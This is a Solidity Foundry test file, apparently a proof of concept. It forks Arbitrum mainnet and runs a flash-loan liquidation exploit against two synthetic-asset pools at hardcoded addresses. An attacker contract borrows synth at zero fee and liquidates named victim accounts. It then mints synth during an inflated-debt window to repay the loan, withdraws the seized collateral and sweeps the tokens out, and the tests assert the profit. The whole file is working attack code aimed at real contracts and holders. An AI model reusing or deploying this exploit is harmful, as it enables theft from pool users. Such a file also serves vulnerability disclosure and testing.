// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {Vm} from "./Vm.sol";

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function decimals() external view returns (uint8);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function transferFrom(address, address, uint256) external returns (bool);
}

interface IWETH is IERC20 {
    function deposit() external payable;
    function withdraw(uint256) external;
}

interface IERC20X is IERC20 {
    function flashLoan(address receiver, address token, uint256 amount, bytes calldata data) external returns (bool);
    function flashFee(address token, uint256 amount) external view returns (uint256);
    function flashLoanFee() external view returns (uint256);
    function maxFlashLoan(address token) external view returns (uint256);
}

interface IPool {
    function deposit(address collateral, uint256 amount, address account) external;
    function withdraw(address collateral, uint256 amount, bool unwrap) external;
    function liquidate(address synthIn, address account, uint256 amount, address outAsset) external;
    function mint(address synthIn, uint256 amountIn, address to) external returns (uint256);
    function burn(address synthIn, uint256 amountIn) external returns (uint256);
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function getAccountLiquidity(address) external view returns (int256 liquidity, uint256 collateral, uint256 debt);
    function getUserDebtUSD(address) external view returns (uint256);
    function getTotalDebtUSD() external view returns (uint256);
    function accountCollateralBalance(address account, address collateral) external view returns (uint256);
    function accountMembership(address collateral, address account) external view returns (bool);
    function equeue() external view returns (address);
}

contract ArbAttacker {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    address constant WETH = 0x82aF49447D8a07e3bd95BD0d56f35241523fBab1;
    address constant ARB  = 0x912CE59144191C1204E64559FE8253a0e49E6548;
    address constant WBTC = 0x2f2a2543B76A4166549F7aaB2e75Bef0aefC5B0f;
    address constant USDC = 0xFF970A61A04b1cA14834A43f5dE4533eBDDB5CC8;

    address constant POOL_C = 0x8d6E834277E4f513BacF83B0A87524c913eF8691;
    address constant POOL_F = 0x0546458d110Dff9D394C0F4621423Bc8f009A779;
    address constant CUSD = 0x1F865DEAa119f67d480c1019DA71eD06Fab18cE4;
    address constant FUSD = 0x8A9e7607635144e89Ca9424ff5B73390843217ab;

    address public owner;

    struct LiqJob {
        address pool;
        address victim;
        address outAsset;
        uint256 amountIn;
    }

    constructor() { owner = msg.sender; }

    receive() external payable {}

    function wrapEth(uint256 amount) external {
        IWETH(WETH).deposit{value: amount}();
    }

    function approveAll(address pool) external {
        IERC20(WETH).approve(pool, type(uint256).max);
        IERC20(ARB).approve(pool, type(uint256).max);
        IERC20(WBTC).approve(pool, type(uint256).max);
        IERC20(USDC).approve(pool, type(uint256).max);
    }

    function depositCollateral(address pool, address token, uint256 amount) external {
        IPool(pool).deposit(token, amount, address(this));
    }

    function attackC(uint256 flashAmount) external {
        // Pool C: victims 0x1034 (WETH/ARB/USDC), 0x54015c (WBTC)
        LiqJob[] memory jobs = new LiqJob[](4);
        jobs[0] = LiqJob(POOL_C, 0x10343A4bda3F4C1a064537eb020196105aeaEe5d, WETH, 1e20);
        jobs[1] = LiqJob(POOL_C, 0x10343A4bda3F4C1a064537eb020196105aeaEe5d, ARB, 1e20);
        jobs[2] = LiqJob(POOL_C, 0x10343A4bda3F4C1a064537eb020196105aeaEe5d, USDC, 1e20);
        jobs[3] = LiqJob(POOL_C, 0x54015c2F05417Af5f1F75AC75cE5a8B62eC7E972, WBTC, 1e20);
        bytes memory data = abi.encode(POOL_C, CUSD, jobs);
        IERC20X(CUSD).flashLoan(address(this), CUSD, flashAmount, data);
    }

    function attackF(uint256 flashAmount) external {
        // Pool F: victims 0x92ff (WETH), 0x90f (USDC)
        LiqJob[] memory jobs = new LiqJob[](2);
        jobs[0] = LiqJob(POOL_F, 0x92Ff028954F615c00aC555f2E852D0E1b85Eb5b3, WETH, 1e20);
        jobs[1] = LiqJob(POOL_F, 0x90f8477c2C34818a98C973B59CDEbFd8B50e0Dc3, USDC, 1e20);
        bytes memory data = abi.encode(POOL_F, FUSD, jobs);
        IERC20X(FUSD).flashLoan(address(this), FUSD, flashAmount, data);
    }

    function onFlashLoan(address, address token, uint256 amount, uint256 fee, bytes calldata data) external returns (bytes32) {
        require(msg.sender == token, "bad lender");
        require(fee == 0, "fee not zero");
        (address pool, address synth, LiqJob[] memory jobs) = abi.decode(data, (address, address, LiqJob[]));
        // 1. Liquidate all target positions. Pool.liquidate burns the collateral-value amount of synth from this contract.
        for (uint256 i = 0; i < jobs.length; i++) {
            IPool(jobs[i].pool).liquidate(synth, jobs[i].victim, jobs[i].amountIn, jobs[i].outAsset);
        }
        // 2. Restore the flash balance by minting the burned synth amount during the inflated-totalDebt window.
        //    Mint an amount comfortably above the burn shortfall, bounded by liquidity from seized + seed collateral.
        uint256 current = IERC20(token).balanceOf(address(this));
        uint256 shortfall = amount - current; // amount of synth burned by liquidations
        // add a small buffer for the burn fee/rounding; mintFee is 2bp
        uint256 mintAmt = shortfall + (shortfall / 1000) + 1e12;
        IPool(pool).mint(synth, mintAmt, address(this));
        // 3. Approve the lender to burn the full flash amount (fee == 0).
        IERC20(token).approve(token, type(uint256).max);
        return keccak256("ERC3156FlashBorrower.onFlashLoan");
    }

    function withdrawAll(address pool, address[] calldata assets, uint256 dustWeth) external {
        for (uint256 i = 0; i < assets.length; i++) {
            uint256 bal = IPool(pool).accountCollateralBalance(address(this), assets[i]);
            if (assets[i] == WETH) {
                if (bal > dustWeth) IPool(pool).withdraw(WETH, bal - dustWeth, false);
            } else if (bal > 0) {
                IPool(pool).withdraw(assets[i], bal, false);
            }
        }
    }

    function sweep(address[] calldata tokens) external {
        require(msg.sender == owner);
        for (uint256 i = 0; i < tokens.length; i++) {
            uint256 b = IERC20(tokens[i]).balanceOf(address(this));
            if (b > 0) IERC20(tokens[i]).transfer(owner, b);
        }
        uint256 e = address(this).balance;
        if (e > 0) payable(owner).transfer(e);
    }
}

contract ZKSynthArbPoC {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    uint256 constant ARB_PIN = 537924627;

    address constant WETH = 0x82aF49447D8a07e3bd95BD0d56f35241523fBab1;
    address constant ARB  = 0x912CE59144191C1204E64559FE8253a0e49E6548;
    address constant WBTC = 0x2f2a2543B76A4166549F7aaB2e75Bef0aefC5B0f;
    address constant USDC = 0xFF970A61A04b1cA14834A43f5dE4533eBDDB5CC8;
    address constant POOL_C = 0x8d6E834277E4f513BacF83B0A87524c913eF8691;
    address constant POOL_F = 0x0546458d110Dff9D394C0F4621423Bc8f009A779;
    address constant CUSD = 0x1F865DEAa119f67d480c1019DA71eD06Fab18cE4;
    address constant FUSD = 0x8A9e7607635144e89Ca9424ff5B73390843217ab;

    ArbAttacker attacker;

    function setUp() public {
        string memory rpc = vm.envString("ARBITRUM_RPC_URL");
        vm.createSelectFork(rpc, ARB_PIN);
        attacker = new ArbAttacker();
        vm.deal(address(attacker), 1 ether);
        attacker.wrapEth(5e15); // 0.005 WETH seed capital (~$7.8)
        attacker.approveAll(POOL_C);
        attacker.approveAll(POOL_F);
    }

    function test_StateAndFlashFee() public {
        require(IERC20X(CUSD).flashLoanFee() == 0, "cUSD flash fee != 0");
        require(IERC20X(FUSD).flashLoanFee() == 0, "fUSD flash fee != 0");
        require(IERC20X(CUSD).maxFlashLoan(CUSD) > 1e30, "cUSD max flash too low");
        require(IERC20X(FUSD).maxFlashLoan(FUSD) > 1e30, "fUSD max flash too low");
        require(IERC20X(CUSD).balanceOf(POOL_C) == 0, "unexpected cUSD in pool C");
        require(IPool(POOL_C).getTotalDebtUSD() > 0, "pool C totalDebt");
        require(IPool(POOL_F).getTotalDebtUSD() > 0, "pool F totalDebt");
    }

    function test_AttackPoolC() public {
        uint256 poolCwethBefore = IERC20(WETH).balanceOf(POOL_C);
        uint256 poolCusdcBefore = IERC20(USDC).balanceOf(POOL_C);
        // seed 0.002 WETH into Pool C as mint liquidity backstop
        attacker.depositCollateral(POOL_C, WETH, 2e15);
        attacker.attackC(1e31);
        address[] memory assets = new address[](4);
        assets[0] = ARB; assets[1] = USDC; assets[2] = WBTC; assets[3] = WETH;
        attacker.withdrawAll(POOL_C, assets, 1e7); // leave 1e7 wei WETH dust for residual debt
        attacker.sweep(_one(WETH));
        attacker.sweep(_one(ARB));
        attacker.sweep(_one(WBTC));
        attacker.sweep(_one(USDC));
        // Starting WETH capital was 5e15; seed 2e15 recovered, plus seized victim WETH.
        uint256 wethAfter = IERC20(WETH).balanceOf(address(this));
        uint256 arbAfter  = IERC20(ARB).balanceOf(address(this));
        uint256 wbtcAfter = IERC20(WBTC).balanceOf(address(this));
        uint256 usdcAfter = IERC20(USDC).balanceOf(address(this));
        require(wethAfter > 5e15 + 1e14, "no WETH profit C");
        require(usdcAfter >= 999, "no USDC profit C");
        require(wbtcAfter >= 2, "no WBTC profit C");
        require(arbAfter >= 1e16 - 1, "no ARB profit C");
        require(IERC20(WETH).balanceOf(POOL_C) < poolCwethBefore, "pool C WETH not reduced");
        require(IERC20(USDC).balanceOf(POOL_C) < poolCusdcBefore, "pool C USDC not reduced");
    }

    function test_AttackPoolF() public {
        uint256 poolFwethBefore = IERC20(WETH).balanceOf(POOL_F);
        uint256 poolFusdcBefore = IERC20(USDC).balanceOf(POOL_F);
        attacker.depositCollateral(POOL_F, WETH, 2e15);
        attacker.attackF(1e31);
        address[] memory assets = new address[](2);
        assets[0] = USDC; assets[1] = WETH;
        attacker.withdrawAll(POOL_F, assets, 1e7);
        attacker.sweep(_one(WETH));
        attacker.sweep(_one(USDC));
        uint256 wethAfter = IERC20(WETH).balanceOf(address(this));
        uint256 usdcAfter = IERC20(USDC).balanceOf(address(this));
        // Starting WETH capital was 5e15; seed 2e15 recovered, plus seized 0.001 WETH.
        require(wethAfter > 5e15 + 9e14, "no WETH profit F");
        require(usdcAfter >= 100000, "no USDC profit F");
        require(IERC20(WETH).balanceOf(POOL_F) < poolFwethBefore, "pool F WETH not reduced");
        require(IERC20(USDC).balanceOf(POOL_F) < poolFusdcBefore, "pool F USDC not reduced");
    }


    function test_lUSDC_blocked_by_stale_oracle() public {
        // lUSDC-balance holders and even 0xc98f (zero lUSDC balance but lUSDC accountCollaterals entry) revert Price not fresh.
        (bool ok,) = POOL_C.call(abi.encodeWithSignature("getAccountLiquidity(address)", 0x1345045F09561b915df37830462162668311aF19));
        require(!ok, "expected revert holder");
        (bool ok2,) = POOL_C.call(abi.encodeWithSignature("getAccountLiquidity(address)", 0xc98F11DAAAC76D3ef368fDF54fbbA34FfD951976));
        require(!ok2, "expected revert 0xc98f");
    }



    function _one(address a) internal pure returns (address[] memory arr) {
        arr = new address[](1); arr[0] = a;
    }
    receive() external payable {}
}
